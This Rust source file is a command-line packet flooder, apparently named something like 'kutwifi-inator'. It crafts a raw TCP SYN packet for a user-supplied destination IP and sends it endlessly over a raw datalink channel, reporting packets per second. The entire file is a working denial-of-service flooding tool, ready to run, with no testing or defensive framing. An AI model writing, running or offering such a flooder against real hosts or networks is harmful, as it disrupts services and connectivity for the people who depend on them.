use std::net::IpAddr;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::time::Duration;

use clap::Parser;
use log::info;
use pnet::datalink;
use pnet::datalink::Channel::Ethernet;
use pnet::packet::PacketSize;
use pnet::packet::ethernet::MutableEthernetPacket;
use pnet::packet::ipv4::MutableIpv4Packet;
use pnet::packet::tcp::{MutableTcpPacket, TcpFlags, TcpOption};
use pnet::util::MacAddr;
use pnet_packet::ethernet::EtherTypes;
use pnet_packet::ip::IpNextHeaderProtocols;
use pnet_packet::ipv6::MutableIpv6Packet;
use pnet_packet::tcp::{ipv4_checksum, ipv6_checksum};

#[derive(Parser)]
struct Args {
    #[arg(long)]
    iface: Option<String>,
    #[arg(long)]
    destination_ip: String,
}

fn main() {
    let running = Arc::new(AtomicBool::new(true));
    let r = running.clone();
    ctrlc::set_handler(move || {
        r.store(false, Ordering::SeqCst);
    })
    .expect("Error setting Ctrl-C handler");

    let args = Args::parse();
    env_logger::init_from_env(
        env_logger::Env::default().filter_or(env_logger::DEFAULT_FILTER_ENV, "info"),
    );

    info!(r" _          _            _  __ _        _             _             ");
    info!(r"| |        | |          (_)/ _(_)      (_)           | |            ");
    info!(r"| | ___   _| |___      ___| |_ _ ______ _ _ __   __ _| |_ ___  _ __ ");
    info!(r"| |/ / | | | __\ \ /\ / / |  _| |______| | '_ \ / _` | __/ _ \| '__|");
    info!(r"|   <| |_| | |_ \ V  V /| | | | |      | | | | | (_| | || (_) | |   ");
    info!(r"|_|\_\\__,_|\__| \_/\_/ |_|_| |_|      |_|_| |_|\__,_|\__\___/|_|   ");
    info!("i will send packet");

    let gateway_mac = MacAddr::from(
        default_net::get_default_gateway()
            .unwrap()
            .mac_addr
            .octets(),
    );
    let destination_ip: IpAddr = args.destination_ip.parse().unwrap();

    let interface = match args.iface {
        Some(iface_str) => datalink::interfaces()
            .into_iter()
            .find(|iface| iface.name == iface_str)
            .unwrap(),
        None => datalink::interfaces()
            .into_iter()
            .find(|iface| iface.is_up() && !iface.is_loopback() && !iface.ips.is_empty())
            .unwrap(),
    };
    let interface_ip: IpAddr = interface
        .ips
        .iter()
        .find_map(|ip| match (destination_ip, ip.ip()) {
            (IpAddr::V4(_), IpAddr::V4(v4)) => Some(IpAddr::V4(v4)),
            (IpAddr::V6(_), IpAddr::V6(v6)) => Some(IpAddr::V6(v6)),
            _ => None,
        })
        .unwrap();
    let interface_mac = match interface.mac {
        Some(mac) => mac,
        None => panic!("Interface does not have a mac address"),
    };

    let (mut tx, mut _rx) = match datalink::channel(&interface, Default::default()) {
        Ok(Ethernet(tx, rx)) => (tx, rx),
        Ok(_) => panic!("Unexpected channel type"),
        Err(e) => panic!("Failed to create channel: {}", e),
    };

    // building the payload
    let tcp_options = &[
        TcpOption::mss(1460),
        TcpOption::nop(),
        TcpOption::nop(),
        TcpOption::sack_perm(),
    ];
    let tcp_options_len: usize = tcp_options
        .iter()
        .map(|opt| 1 + opt.length.len() + opt.data.len())
        .sum();
    let tcp_header_len = 20 + tcp_options_len.div_ceil(4) * 4;
    let data_offset = (tcp_header_len / 4) as u8;

    let eth_header_len = 14;
    let (ip_header_len, ether_type) = match destination_ip {
        IpAddr::V4(_) => (20, EtherTypes::Ipv4),
        IpAddr::V6(_) => (40, EtherTypes::Ipv6),
    };
    let total_packet_len = eth_header_len + ip_header_len + tcp_header_len;

    let mut packet_buffer = vec![0u8; total_packet_len];
    let (eth_buf, rest) = packet_buffer.split_at_mut(eth_header_len);
    let (ip_buf, tcp_buf) = rest.split_at_mut(ip_header_len);

    let mut tcp_packet = MutableTcpPacket::new(tcp_buf).unwrap();
    tcp_packet.set_source(1001);
    tcp_packet.set_destination(1001);
    tcp_packet.set_sequence(0);
    tcp_packet.set_acknowledgement(0);
    tcp_packet.set_data_offset(data_offset);
    tcp_packet.set_reserved(0);
    tcp_packet.set_flags(TcpFlags::SYN);
    tcp_packet.set_window(32768);
    tcp_packet.set_urgent_ptr(0);
    tcp_packet.set_options(tcp_options);
    match (interface_ip, destination_ip) {
        (IpAddr::V4(src), IpAddr::V4(dst)) => {
            tcp_packet.set_checksum(ipv4_checksum(&tcp_packet.to_immutable(), &src, &dst));
        }
        (IpAddr::V6(src), IpAddr::V6(dst)) => {
            tcp_packet.set_checksum(ipv6_checksum(&tcp_packet.to_immutable(), &src, &dst));
        }
        _ => panic!("ah yes, make it make sense"),
    }

    match (interface_ip, destination_ip) {
        (IpAddr::V4(src), IpAddr::V4(dst)) => {
            let mut ip_packet = MutableIpv4Packet::new(ip_buf).unwrap();
            ip_packet.set_version(4);
            ip_packet.set_header_length(5);
            ip_packet.set_dscp(0);
            ip_packet.set_ecn(0);
            ip_packet.set_total_length((ip_header_len + tcp_packet.packet_size()) as u16);
            ip_packet.set_identification(0);
            ip_packet.set_flags(0b010); // don't fragment please :pleading:
            ip_packet.set_fragment_offset(0);
            ip_packet.set_ttl(64);
            ip_packet.set_next_level_protocol(IpNextHeaderProtocols::Tcp);
            ip_packet.set_source(src);
            ip_packet.set_destination(dst);
            ip_packet.set_options(&[]);
            ip_packet.set_checksum(pnet_packet::ipv4::checksum(&ip_packet.to_immutable()));
        }
        (IpAddr::V6(src), IpAddr::V6(dst)) => {
            let mut ip_packet = MutableIpv6Packet::new(ip_buf).unwrap();
            ip_packet.set_version(6);
            ip_packet.set_traffic_class(0);
            ip_packet.set_flow_label(0);
            ip_packet.set_payload_length(tcp_packet.packet_size() as u16);
            ip_packet.set_next_header(IpNextHeaderProtocols::Tcp);
            ip_packet.set_hop_limit(64);
            ip_packet.set_source(src);
            ip_packet.set_destination(dst);
        }
        _ => panic!("how the fuck did we get here?"),
    }

    let mut eth_packet = MutableEthernetPacket::new(eth_buf).unwrap();
    eth_packet.set_source(interface_mac);
    eth_packet.set_destination(gateway_mac);
    eth_packet.set_ethertype(ether_type);

    // I WILL SEND PACKETS
    let packet_count = Arc::new(AtomicU64::new(0));
    let pc = packet_count.clone();
    let r2 = running.clone();
    std::thread::spawn(move || {
        while r2.load(Ordering::SeqCst) {
            std::thread::sleep(Duration::from_secs(5));
            let count = pc.swap(0, Ordering::Relaxed);
            info!("{} pps", count / 5);
        }
    });

    while running.load(Ordering::SeqCst) {
        let _ = tx.send_to(&packet_buffer, None);
        packet_count.fetch_add(1, Ordering::Relaxed);
    }
}
